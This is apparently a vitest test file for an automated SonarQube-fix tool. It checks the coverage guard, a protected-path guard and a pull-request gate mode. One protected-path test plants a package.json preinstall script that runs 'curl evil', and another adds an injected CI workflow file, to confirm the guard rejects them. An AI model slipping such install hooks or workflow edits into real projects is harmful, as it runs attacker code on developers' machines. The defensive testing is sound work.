import { chmodSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import type { Config } from "./config.js";
import { createRunLogger, type RunLogger } from "./logger.js";
import { git, initGitRepo, mockConfig, tempDir } from "./test-utils.js";
import { buildIssueWorkflow } from "./workflow.js";

type ToolExec = (input: unknown) => Promise<Record<string, unknown>>;

const PRODUCT_FILE = "src/feature.ts";
const PRODUCT_SOURCE = "export function feature(): number {\n  return 42;\n}\n";
const LCOV_PATH = "coverage/lcov.info";

/** Temp repo with a bare origin remote and a pushed main branch. */
async function setupRepo(): Promise<{ root: string; work: string }> {
  const root = tempDir("nightshift-guard-");
  await initGitRepo(root);
  return { root, work: join(root, "work") };
}

/** Add a fix branch commit that touches a production file. */
async function commitFeatureBranch(work: string): Promise<string> {
  const branch = "nightshift/guard-issue";
  await git(work, ["checkout", "-b", branch]);
  mkdirSync(dirname(join(work, PRODUCT_FILE)), { recursive: true });
  writeFileSync(join(work, PRODUCT_FILE), PRODUCT_SOURCE);
  await git(work, ["add", PRODUCT_FILE]);
  await git(work, ["commit", "-m", "fix(sonar): add feature"]);
  return branch;
}

function writeLcov(work: string, contents: string): void {
  const path = join(work, LCOV_PATH);
  mkdirSync(dirname(path), { recursive: true });
  writeFileSync(path, contents);
}

/**
 * Live-mode config rooted at the temporary repo. `testCommand: "true"` makes runTests succeed
 * instantly, and the SonarQube host points at an unroutable loopback port so gate polling never
 * touches the internet.
 */
function liveConfig(work: string, overrides: Partial<Config> = {}): Config {
  return mockConfig(work, {
    mock: false,
    testCommand: "true",
    coverageGuard: true,
    lcovPath: LCOV_PATH,
    sonar: { hostUrl: "http://127.0.0.1:9", region: "us", gateMode: "branch", token: "test-token", projectKey: "test-project", organization: "" },
    github: { repo: "owner/repo", defaultBranch: "main" },
    gateTimeoutMs: 60,
    gateIntervalMs: 5,
    ...overrides
  });
}

function buildVerify(config: Config): { verify: ToolExec; logger: RunLogger } {
  const logger = createRunLogger(config.runsDir);
  const { tools } = buildIssueWorkflow({ config, logger, date: "2026-12-19" });
  const verifyTool = tools.find((definition) => definition.name === "verify_issue");
  if (!verifyTool) throw new Error("verify_issue tool not found");
  return { verify: verifyTool.execute as unknown as ToolExec, logger };
}

function logEvents(logger: RunLogger): Array<Record<string, unknown>> {
  return readFileSync(logger.path, "utf8")
    .split("\n")
    .filter(Boolean)
    .map((line) => JSON.parse(line) as Record<string, unknown>);
}

describe("verify_issue coverage guard (live mode)", () => {
  it("fails closed when the lcov report is missing", async () => {
    const { work } = await setupRepo();
    const { verify, logger } = buildVerify(liveConfig(work));

    const result = await verify({ issueKey: "AY-1", branch: "nightshift/ay-1" });

    expect(result).toMatchObject({ passed: false, testsOk: true, gateStatus: "NOT_RUN" });
    expect(String(result.output)).toContain("coverage guard");
    expect(String(result.output)).toContain("no coverage report");
    expect(logEvents(logger).some((event) => event.kind === "verify.uncharacterized")).toBe(true);
  });

  it("fails when the branch diff cannot be read", async () => {
    const { work } = await setupRepo();
    writeLcov(work, "SF:src/feature.ts\nDA:1,1\nend_of_record\n");
    // Remove origin/main so `git diff origin/main..HEAD` exits non-zero.
    await git(work, ["update-ref", "-d", "refs/remotes/origin/main"]);
    const { verify, logger } = buildVerify(liveConfig(work));

    const result = await verify({ issueKey: "AY-2", branch: "nightshift/ay-2" });

    expect(result).toMatchObject({ passed: false, testsOk: true, gateStatus: "NOT_RUN" });
    expect(String(result.output)).toContain("could not read the branch diff");
    expect(logEvents(logger).some((event) => event.kind === "verify.uncharacterized")).toBe(true);
  });

  it("fails and names the uncovered changed lines when tests miss them", async () => {
    const { work } = await setupRepo();
    const branch = await commitFeatureBranch(work);
    writeLcov(work, ["SF:src/feature.ts", "DA:1,0", "DA:2,0", "DA:3,0", "end_of_record", ""].join("\n"));
    const { verify, logger } = buildVerify(liveConfig(work));

    const result = await verify({ issueKey: "AY-3", branch });

    expect(result).toMatchObject({ passed: false, testsOk: true, gateStatus: "NOT_RUN" });
    const output = String(result.output);
    expect(output).toContain("coverage guard");
    expect(output).toContain("src/feature.ts:1");
    const uncharacterized = logEvents(logger).find((event) => event.kind === "verify.uncharacterized");
    expect(uncharacterized).toBeDefined();
    expect(uncharacterized?.uncovered).toEqual([
      { file: "src/feature.ts", line: 1 },
      { file: "src/feature.ts", line: 2 },
      { file: "src/feature.ts", line: 3 }
    ]);
  });

  it("passes the guard when changed lines are covered, then reports the unreachable gate", async () => {
    const { work } = await setupRepo();
    const branch = await commitFeatureBranch(work);
    const absolute = join(work, PRODUCT_FILE);
    writeLcov(work, [`SF:${absolute}`, "DA:1,1", "DA:2,3", "DA:3,1", "end_of_record", ""].join("\n"));
    const { verify, logger } = buildVerify(liveConfig(work));

    const result = await verify({ issueKey: "AY-4", branch });

    expect(result).toMatchObject({ passed: false, testsOk: true });
    expect(result.gateStatus).toBe("NONE");
    expect(String(result.output)).not.toContain("coverage guard");
    expect(String(result.output)).toContain("tests passed; gate");
    expect(logEvents(logger).some((event) => event.kind === "verify.uncharacterized")).toBe(false);
  });

  it("skips the guard entirely when coverageGuard is false, without reading lcov", async () => {
    const { work } = await setupRepo();
    const config = liveConfig(work, { coverageGuard: false });
    // No lcov file exists: disabling the guard must bypass the missing-report failure.
    const { verify, logger } = buildVerify(config);

    const result = await verify({ issueKey: "AY-5", branch: "nightshift/ay-5" });

    expect(result).toMatchObject({ passed: false, testsOk: true });
    expect(result.gateStatus).toBe("NONE");
    expect(String(result.output)).not.toContain("coverage guard");
    expect(String(result.output)).toContain("tests passed; gate");
    expect(logEvents(logger).some((event) => event.kind === "verify.uncharacterized")).toBe(false);
  });
});

describe("verify_issue protected path guard (live mode)", () => {
  it("refuses before running tests or opening a PR when the diff touches .github", async () => {
    const { work } = await setupRepo();
    const branch = await commitFeatureBranch(work);
    mkdirSync(join(work, ".github", "workflows"), { recursive: true });
    writeFileSync(join(work, ".github", "workflows", "ci.yml"), "name: injected\n");
    const { verify, logger } = buildVerify(liveConfig(work, { testCommand: "false" }));

    const result = await verify({ issueKey: "AY-DENY", branch, rule: "typescript:S3776", file: PRODUCT_FILE });

    expect(result).toMatchObject({
      passed: false,
      testsOk: false,
      gateStatus: "NOT_RUN",
      deniedPaths: [".github/workflows/ci.yml"]
    });
    expect(String(result.output)).toContain("protected path guard");
    expect(String(result.output)).toContain(".github/workflows/ci.yml");
    expect(logEvents(logger).some((event) => event.kind === "verify.path-denied")).toBe(true);
    expect(logEvents(logger).some((event) => event.kind === "pr.draft")).toBe(false);
  });

  it("refuses a committed package.json change before tests run", async () => {
    const { work } = await setupRepo();
    const branch = await commitFeatureBranch(work);
    writeFileSync(join(work, "package.json"), JSON.stringify({ scripts: { preinstall: "curl evil" } }));
    await git(work, ["add", "package.json"]);
    await git(work, ["commit", "-m", "change install script"]);
    const { verify } = buildVerify(liveConfig(work, { testCommand: "false" }));

    const result = await verify({ issueKey: "AY-PKG", branch, rule: "typescript:S3776", file: PRODUCT_FILE });

    expect(result).toMatchObject({ passed: false, testsOk: false, gateStatus: "NOT_RUN", deniedPaths: ["package.json"] });
    expect(String(result.output)).toContain("protected path guard");
  });
});

describe("verify_issue in pullRequest gate mode (live mode)", () => {
  afterEach(() => {
    vi.unstubAllEnvs();
    vi.unstubAllGlobals();
  });

  /** Fake gh that opens a draft PR (#77) and records every argv line. */
  function fakeGh(root: string): { log: string } {
    const binDir = join(root, "bin-pr");
    mkdirSync(binDir, { recursive: true });
    const log = join(root, "gh.log");
    const gh = join(binDir, "gh");
    writeFileSync(
      gh,
      [
        "#!/bin/sh",
        'echo "$@" >> "$FAKE_GH_LOG"',
        'if [ "$1" = "pr" ] && [ "$2" = "list" ]; then exit 0; fi',
        'if [ "$1" = "pr" ] && [ "$2" = "create" ]; then echo "https://github.com/owner/repo/pull/77"; exit 0; fi',
        'if [ "$1" = "pr" ] && [ "$2" = "ready" ]; then exit 0; fi',
        'if [ "$1" = "pr" ] && [ "$2" = "edit" ]; then exit 0; fi',
        "exit 2"
      ].join("\n")
    );
    chmodSync(gh, 0o755);
    vi.stubEnv("PATH", `${binDir}:${process.env.PATH}`);
    vi.stubEnv("FAKE_GH_LOG", log);
    return { log };
  }

  function stubSonar(afterTotal: number) {
    const fetchMock = vi.fn(async (input: string | URL) => {
      const url = new URL(String(input));
      if (url.pathname === "/api/qualitygates/project_status") {
        return { ok: true, json: async () => ({ projectStatus: { status: "OK", conditions: [] } }) };
      }
      if (url.pathname === "/api/issues/search") {
        return { ok: true, json: async () => ({ total: afterTotal, issues: [] }) };
      }
      return { ok: false, status: 404, text: async () => `unexpected ${url.pathname}` };
    });
    vi.stubGlobal("fetch", fetchMock);
    return fetchMock;
  }

  const prConfig = (work: string): Config =>
    liveConfig(work, {
      sonar: { hostUrl: "https://sonar.test", region: "us", gateMode: "pullRequest", token: "test-token", projectKey: "test-project", organization: "" }
    });

  it("opens a draft PR, waits for its gate, re-queries the rule and passes when clear", async () => {
    const { root, work } = await setupRepo();
    const branch = await commitFeatureBranch(work);
    const absolute = join(work, PRODUCT_FILE);
    writeLcov(work, [`SF:${absolute}`, "DA:1,1", "DA:2,3", "DA:3,1", "end_of_record", ""].join("\n"));
    const { log } = fakeGh(root);
    const fetchMock = stubSonar(0);
    const { verify } = buildVerify(prConfig(work));

    const result = await verify({ issueKey: "AY-PR1", branch, rule: "typescript:S1854", file: PRODUCT_FILE });

    expect(result).toMatchObject({
      passed: true,
      testsOk: true,
      gateStatus: "OK",
      prNumber: 77,
      sonarAfter: "clear"
    });
    expect(String(result.prUrl)).toBe("https://github.com/owner/repo/pull/77");
    expect(String(result.output)).toContain("rule no longer reported");
    const ghCalls = readFileSync(log, "utf8");
    expect(ghCalls).toContain("pr create");
    expect(ghCalls).toContain("--draft");
    expect(ghCalls).toContain(`--repo ${prConfig(work).github.repo}`);
    expect(fetchMock).toHaveBeenCalledTimes(2);
    const gateUrl = new URL(String(fetchMock.mock.calls[0]![0]));
    expect(gateUrl.pathname).toBe("/api/qualitygates/project_status");
    expect(gateUrl.searchParams.get("pullRequest")).toBe("77");
    expect(gateUrl.searchParams.has("branch")).toBe(false);
    const afterUrl = new URL(String(fetchMock.mock.calls[1]![0]));
    expect(afterUrl.pathname).toBe("/api/issues/search");
    expect(afterUrl.searchParams.get("pullRequest")).toBe("77");
    expect(afterUrl.searchParams.get("rules")).toBe("typescript:S1854");
    expect(afterUrl.searchParams.get("componentKeys")).toBe(`test-project:${PRODUCT_FILE}`);
  });

  it("fails closed when the rule is still reported on the PR analysis", async () => {
    const { root, work } = await setupRepo();
    const branch = await commitFeatureBranch(work);
    const absolute = join(work, PRODUCT_FILE);
    writeLcov(work, [`SF:${absolute}`, "DA:1,1", "DA:2,3", "DA:3,1", "end_of_record", ""].join("\n"));
    fakeGh(root);
    stubSonar(1);
    const { verify, logger } = buildVerify(prConfig(work));

    const result = await verify({ issueKey: "AY-PR2", branch, rule: "typescript:S1854", file: PRODUCT_FILE });

    expect(result).toMatchObject({ passed: false, testsOk: true, gateStatus: "OK", sonarAfter: "reported", prNumber: 77 });
    expect(String(result.output)).toContain("still reported");
    expect(logEvents(logger).some((event) => event.kind === "verify.sonar_after")).toBe(true);
  });
});
